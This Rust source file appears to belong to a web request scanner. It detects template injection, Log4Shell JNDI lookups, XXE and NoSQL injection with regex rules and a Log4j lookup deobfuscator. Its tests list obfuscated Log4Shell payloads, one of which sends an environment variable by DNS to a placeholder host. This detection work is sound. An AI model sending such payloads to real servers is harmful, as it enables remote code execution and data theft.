//! Template injection, Log4Shell/JNDI, XXE and NoSQL injection.

use super::Hit;
use super::rules::Rule;
use regex::Regex;

pub struct Misc {
    ssti_probe: Regex,
    ssti_py_in: Regex,
    ssti_py_any: Regex,
    ssti_java: Regex,
    ssti_erb: Regex,
    jndi_plain: Regex,
    jndi_other: Regex,
    xxe_ext: Regex,
    xxe_xinclude: Regex,
    nosql_bracket: Regex,
    nosql_value: Regex,
    nosql_js: Regex,
    nosql_stmt: Regex,
    xxe_schema: Regex,
    xxe_schemaloc: Regex,
}

use super::re;

/// Hosts that publish standard DTDs (HTML, XHTML, SVG, plist, DocBook, Java frameworks).
const DTD_HOSTS: &[&str] = &[
    "w3.org",
    "apple.com",
    "oasis-open.org",
    "docbook.org",
    "mybatis.org",
    "hibernate.org",
    "hibernate.sourceforge.net",
    "springframework.org",
    "apache.org",
    "java.sun.com",
    "jboss.org",
    "wapforum.org",
    "openmobilealliance.org",
    "freedesktop.org",
    "netscape.com",
];

/// A `<!DOCTYPE>` whose external DTD would make a parser fetch something an attacker chose.
///
/// * `SYSTEM "..."`: a finding (as before 0.5.1), except HTML5's `about:legacy-compat` and an
///   http(s) DTD on a host that publishes standard DTDs. An empty or relative system id counts:
///   XXE probes use them with an entity they never declare (`<!DOCTYPE x SYSTEM "">...&send;`).
/// * `PUBLIC "-//..." "..."`: a finding only when the system id points somewhere else than a
///   standard DTD host: a non-http scheme (`file:`, `ftp:`, `jar:` ...), `//host` or `\\host`, or
///   an http(s) host that publishes no standard DTD. HTML 4, XHTML, Apple plist, DocBook and
///   MyBatis doctypes pass: they are in every uploaded web page and settings file.
fn foreign_dtd(lower: &str) -> Option<usize> {
    let mut from = 0;
    while let Some(p) = lower[from..].find("<!doctype") {
        let at = from + p;
        from = at + 9;
        let decl = &lower[at..];
        let mut end = decl.find(['>', '[']).unwrap_or(decl.len()).min(600);
        while !decl.is_char_boundary(end) {
            end -= 1;
        }
        let decl = &decl[..end];
        // Quoted literals: the public id (PUBLIC) and the system id.
        let mut lits = Vec::new();
        let mut rest = decl;
        while let Some(q) = rest.find(['"', '\'']) {
            let quote = rest.as_bytes()[q] as char;
            let Some(len) = rest[q + 1..].find(quote) else {
                break;
            };
            lits.push(&rest[q + 1..q + 1 + len]);
            rest = &rest[q + 1 + len + 1..];
        }
        // The keyword comes before the first literal.
        let head = decl.split(['"', '\'']).next().unwrap_or("");
        let system = head.split_whitespace().any(|w| w == "system");
        let public = head.split_whitespace().any(|w| w == "public");
        if system {
            let Some(sys) = lits.first() else {
                return Some(at); // SYSTEM without a literal: malformed on purpose
            };
            let sys = sys.trim();
            if sys == "about:legacy-compat" || standard_dtd_url(sys) {
                continue;
            }
            return Some(at);
        }
        if public {
            let Some(sys) = lits.get(1).map(|s| s.trim()) else {
                continue; // a public id alone: nothing is fetched by location
            };
            if sys.is_empty() || standard_dtd_url(sys) {
                continue;
            }
            let remote = sys.starts_with("//") || sys.starts_with("\\\\") || sys.contains(':');
            // A drive letter (c:\...) is local to the parser; anything else with a scheme is not.
            let drive = sys.len() > 2
                && sys.as_bytes()[1] == b':'
                && sys.as_bytes()[0].is_ascii_alphabetic()
                && !sys.contains("://");
            if remote && !drive {
                return Some(at);
            }
        }
    }
    None
}

/// An http(s) URL on a host that publishes standard DTDs.
fn standard_dtd_url(sys: &str) -> bool {
    let Some(after) = sys
        .strip_prefix("http://")
        .or_else(|| sys.strip_prefix("https://"))
    else {
        return false;
    };
    let host = after.split(['/', '?', '#']).next().unwrap_or("");
    let host = host.rsplit('@').next().unwrap_or("");
    let host = host.split(':').next().unwrap_or("");
    DTD_HOSTS
        .iter()
        .any(|d| host == *d || host.ends_with(&format!(".{d}")))
}

const NOSQL_OPS: &[&str] = &[
    "$ne",
    "$eq",
    "$gt",
    "$gte",
    "$lt",
    "$lte",
    "$in",
    "$nin",
    "$regex",
    "$exists",
    "$or",
    "$and",
    "$not",
    "$nor",
    "$expr",
    "$elemmatch",
    "$all",
    "$size",
    "$type",
    "$mod",
    "$text",
    "$jsonschema",
    "$options",
];
const NOSQL_JS_OPS: &[&str] = &["$where", "$function", "$accumulator"];

impl Misc {
    pub fn new() -> Self {
        Misc {
            ssti_probe: re(concat!(
                r#"\{\{\s*['"]?\d+['"]?\s*[*+]\s*['"]?\d+['"]?\s*\}\}|\$\{\s*\d+\s*[*+]\s*\d+\s*\}|#\{\s*\d+\s*[*+]\s*\d+\s*\}"#,
                r"|\*\{\s*\d+\s*[*+]\s*\d+\s*\}|<%[=-]?\s*\d+\s*[*+]\s*\d+\s*%>|\{\{=\s*\d+\s*\*\s*\d+|@\(\s*\d+\s*\*\s*\d+\s*\)",
                r"|\{php\}|\{\{\s*\d+\s*\*\s*\d+\s*\||\{%-?\s*print\s*\(?\s*\d+\s*[*+]\s*\d+"
            )),
            ssti_py_in: re(concat!(
                r"(?:\{\{|\{%)[^}]{0,240}?(?:__class__|__mro__|__subclasses__|__globals__|__builtins__|__import__|__init__|__base__",
                r"|\bconfig\b|\bself\b|request\.application|request\s*\|\s*attr|\blipsum\b|\bcycler\b|\bjoiner\b|\bnamespace\b",
                r"|url_for|get_flashed_messages|\|\s*attr\s*\(|getattr|popen|\bos\.|_self\.env|registerundefinedfiltercallback",
                r"|\bconstructor\b|\bprocess\.|require\s*\(|\bimport\s+os|\.system\s*\()"
            )),
            ssti_py_any: re(
                r"__class__\s*\.\s*__|__subclasses__\s*\(|__mro__|__globals__\s*\[|__builtins__\s*\[|\.__init__\s*\.\s*__globals__",
            ),
            ssti_java: re(concat!(
                r"freemarker\.template\.utility\.(?:execute|objectconstructor|jythonruntime)|<#assign\b|\?new\s*\(\s*\)",
                r"|#set\s*\(\s*\$|\$class\.inspect|\.class\.forname|(?:\$\{|#\{|\*\{)\s*t\s*\(",
                r#"|(?:\$\{|#\{|\{\{)[^}]{0,120}\.getclass\s*\(|\$\{\s*['"]{2}\s*\.|\$\{\s*(?:pagecontext|applicationscope|sessionscope)\b"#,
                r"|[$#]\{\s*@|\[\[\$\{|\$\{\s*#(?:_memberaccess|context|request|response|application|session)"
            )),
            ssti_erb: re(
                r"<%[=-]?\s*(?:system|exec|`|%x|eval|require|file\.|io\.|dir\.|kernel|runtime|request\.|response\.write|server\.|process\.|global\.process|open\s*\()",
            ),
            jndi_plain: re(r"jndi\s*:\s*(?:ldap|ldaps|rmi|dns|iiop|corba|nds|nis|http|https)\b"),
            jndi_other: re(
                r"\$\{(?:env|sys|java|ctx|main|bundle|docker|k8s|spring|web|marker|log4j|sd|map|base64|upper|lower|date|hostname)\s*:",
            ),
            xxe_ext: re("<!entity\\s+(?:%\\s*)?[^\\s>]+\\s+(?:system|public)\\b|<!entity\\s+%"),
            xxe_xinclude: re(
                r#"<xi:include\b|xmlns:xi\s*=\s*['"]http://www\.w3\.org/2001/xinclude"#,
            ),
            nosql_bracket: re(
                r"\[\s*\$(?:ne|eq|gt|gte|lt|lte|in|nin|regex|where|exists|or|and|not|nor|expr|elemmatch|all|size|type|text|function|accumulator)\s*\]",
            ),
            nosql_value: re(
                r#"[{,]\s*["']?\$(?:ne|gt|gte|lt|lte|regex|where|nin|exists|or|and|not|nor|expr|elemmatch|eq|in|function)["']?\s*:"#,
            ),
            nosql_js: re(concat!(
                r#"\$where\s*["']?\s*:|\bthis\.\w+\s*(?:==|!=|\.match\s*\()|['"]\s*\|\|\s*['"]?\w+['"]?\s*===?\s*['"]?\w|['"]\s*;\s*return\s+(?:true|1)\b"#,
                r#"|\bdb\.\w+\.(?:find|drop|insert|remove|update)\s*\(|['"]\s*;\s*while\s*\(\s*(?:true|1)\s*\)|['"]\s*&&\s*this\."#
            )),
            // A value that *starts* by terminating a JS expression and declaring a variable.
            nosql_stmt: re(
                r#"^\s*['"]?\s*[0-9a-z]{0,12}\s*['"]?\s*\)?\s*;\s*(?:var|let|const)\s+[a-z_$][\w$]*\s*=|\bdo\s*\{[^}]{0,200}\}\s*while\s*\(\s*[a-z_$][\w$]*\s*-\s*[a-z_$][\w$]*"#,
            ),
            xxe_schema: re(
                r#"<(?:[a-z0-9_-]+:)?(?:include|import|redefine|override)\b[^>]{0,300}\b(?:schemalocation|namespace)\s*=\s*["'](?:https?|ftp|file)?:?//"#,
            ),
            xxe_schemaloc: re(
                r#"\bxsi:(?:no)?(?:namespace)?schemalocation\s*=\s*["'][^"']{0,200}(?:https?|ftp|file)://"#,
            ),
        }
    }

    pub fn ssti(&self, lower: &str, out: &mut Vec<Hit>) {
        let found = self
            .ssti_probe
            .find(lower)
            .map(|m| (Rule::SstiProbe, m))
            .or_else(|| self.ssti_py_in.find(lower).map(|m| (Rule::SstiPython, m)))
            .or_else(|| self.ssti_py_any.find(lower).map(|m| (Rule::SstiPython, m)))
            .or_else(|| self.ssti_java.find(lower).map(|m| (Rule::SstiJava, m)))
            .or_else(|| self.ssti_erb.find(lower).map(|m| (Rule::SstiErb, m)));
        if let Some((rule, m)) = found {
            out.push(Hit {
                rule,
                start: m.start(),
                end: m.end(),
            });
        }
    }

    pub fn jndi(&self, lower: &str, out: &mut Vec<Hit>) {
        if let Some(m) = self.jndi_plain.find(lower) {
            out.push(Hit {
                rule: Rule::JndiLookup,
                start: m.start().saturating_sub(2),
                end: m.end(),
            });
            return;
        }
        if lower.contains("${") {
            let resolved = resolve_lookups(lower);
            if resolved.contains("${jndi:") {
                let at = lower.find("${").unwrap_or(0);
                out.push(Hit {
                    rule: Rule::JndiLookup,
                    start: at,
                    end: (at + 60).min(lower.len()),
                });
                return;
            }
            if let Some(m) = self.jndi_other.find(lower) {
                out.push(Hit {
                    rule: Rule::JndiOtherLookup,
                    start: m.start(),
                    end: m.end(),
                });
            }
        }
    }

    pub fn xxe(&self, lower: &str, out: &mut Vec<Hit>) {
        if lower.contains("<!") {
            if let Some(m) = self.xxe_ext.find(lower) {
                out.push(Hit {
                    rule: Rule::XxeExternalEntity,
                    start: m.start(),
                    end: m.end(),
                });
            } else if let Some(at) = foreign_dtd(lower) {
                out.push(Hit {
                    rule: Rule::XxeExternalEntity,
                    start: at,
                    end: (at + 120).min(lower.len()),
                });
            } else if lower.contains("<!doctype")
                && lower.matches("<!entity").count() >= 2
                && lower.matches('&').count() >= 3
            {
                let at = lower.find("<!entity").unwrap_or(0);
                out.push(Hit {
                    rule: Rule::XxeEntityExpansion,
                    start: at,
                    end: at + 40,
                });
            }
        }
        if lower.contains("schema")
            && let Some(m) = self.xxe_schema.find(lower)
        {
            out.push(Hit {
                rule: Rule::XxeSchemaInclude,
                start: m.start(),
                end: m.end(),
            });
        }
        if lower.contains("schemalocation")
            && let Some(m) = self.xxe_schemaloc.find(lower)
        {
            out.push(Hit {
                rule: Rule::XxeSchemaLocation,
                start: m.start(),
                end: m.end(),
            });
        }
        if let Some(m) = self.xxe_xinclude.find(lower) {
            out.push(Hit {
                rule: Rule::XxeXinclude,
                start: m.start(),
                end: m.end(),
            });
        }
    }

    /// `is_key`: the value is a parameter name / JSON key.
    pub fn nosqli(&self, lower: &str, is_key: bool, out: &mut Vec<Hit>) {
        if is_key {
            let k = lower.trim();
            if NOSQL_JS_OPS.contains(&k) {
                out.push(Hit {
                    rule: Rule::NosqliJs,
                    start: 0,
                    end: lower.len(),
                });
                return;
            }
            if NOSQL_OPS.contains(&k) {
                out.push(Hit {
                    rule: Rule::NosqliOperator,
                    start: 0,
                    end: lower.len(),
                });
                return;
            }
            if let Some(m) = self.nosql_bracket.find(lower) {
                out.push(Hit {
                    rule: Rule::NosqliBracket,
                    start: m.start(),
                    end: m.end(),
                });
            }
            return;
        }
        if lower.contains('$')
            && let Some(m) = self.nosql_value.find(lower)
        {
            out.push(Hit {
                rule: Rule::NosqliOperator,
                start: m.start(),
                end: m.end(),
            });
            return;
        }
        // Every alternative needs `$`, `.` or a quote.
        let b = lower.as_bytes();
        if (memchr::memchr3(b'$', b'.', b'\'', b).is_some() || memchr::memchr(b'"', b).is_some())
            && let Some(m) = self.nosql_js.find(lower)
        {
            out.push(Hit {
                rule: Rule::NosqliJs,
                start: m.start(),
                end: m.end(),
            });
        }
        if lower.contains(';')
            && let Some(m) = self.nosql_stmt.find(lower)
        {
            out.push(Hit {
                rule: Rule::NosqliJsStatement,
                start: m.start(),
                end: m.end(),
            });
        }
    }
}

/// Resolve Log4j lookup obfuscation: `${lower:j}` -> `j`, `${::-j}` / `${env:X:-j}` -> `j`,
/// `${date:'j'}` -> `j`; unknown lookups collapse to `x`. Innermost first, bounded iterations.
pub fn resolve_lookups(s: &str) -> String {
    let mut cur = s.to_string();
    for _ in 0..32 {
        // Find innermost "${...}": a "${" with no "${" before its closing "}".
        let Some(open) = innermost(&cur) else { break };
        let close = match cur[open + 2..].find('}') {
            Some(c) => open + 2 + c,
            None => break,
        };
        let content = &cur[open + 2..close];
        if content.starts_with("jndi:") || content.starts_with("jndi :") {
            break;
        }
        let rep: String = if let Some(r) = content
            .strip_prefix("lower:")
            .or_else(|| content.strip_prefix("upper:"))
        {
            r.to_string()
        } else if let Some(i) = content.find(":-") {
            content[i + 2..].to_string()
        } else if let Some(r) = content.strip_prefix("date:") {
            r.trim_matches(|c| c == '\'' || c == '"').to_string()
        } else {
            "x".to_string()
        };
        cur.replace_range(open..=close, &rep);
    }
    cur
}

fn innermost(s: &str) -> Option<usize> {
    let b = s.as_bytes();
    let mut last_open: Option<usize> = None;
    let mut i = 0;
    while i + 1 < b.len() {
        if b[i] == b'$' && b[i + 1] == b'{' {
            last_open = Some(i);
            i += 2;
            continue;
        }
        if b[i] == b'}'
            && let Some(o) = last_open
        {
            // Skip a "${jndi:..." that still contains nested lookups: they were resolved first.
            if !s[o + 2..].starts_with("jndi:") {
                return Some(o);
            }
            // jndi with no nested lookups left: nothing more to resolve.
            return None;
        }
        i += 1;
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn log4j_obfuscation() {
        for p in [
            "${jndi:ldap://x.y/a}",
            "${${lower:j}ndi:ldap://x/a}",
            "${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://x/a}",
            "${${env:nan:-j}ndi${env:nan:-:}${env:nan:-l}dap://x/a}",
            "${j${k8s:k5:-nd}i:ldap://x}",
            "${jndi:dns://${env:user}.x.y}",
        ] {
            let m = Misc::new();
            let mut out = Vec::new();
            m.jndi(p, &mut out);
            assert!(!out.is_empty(), "missed {p} -> {}", resolve_lookups(p));
        }
    }
}
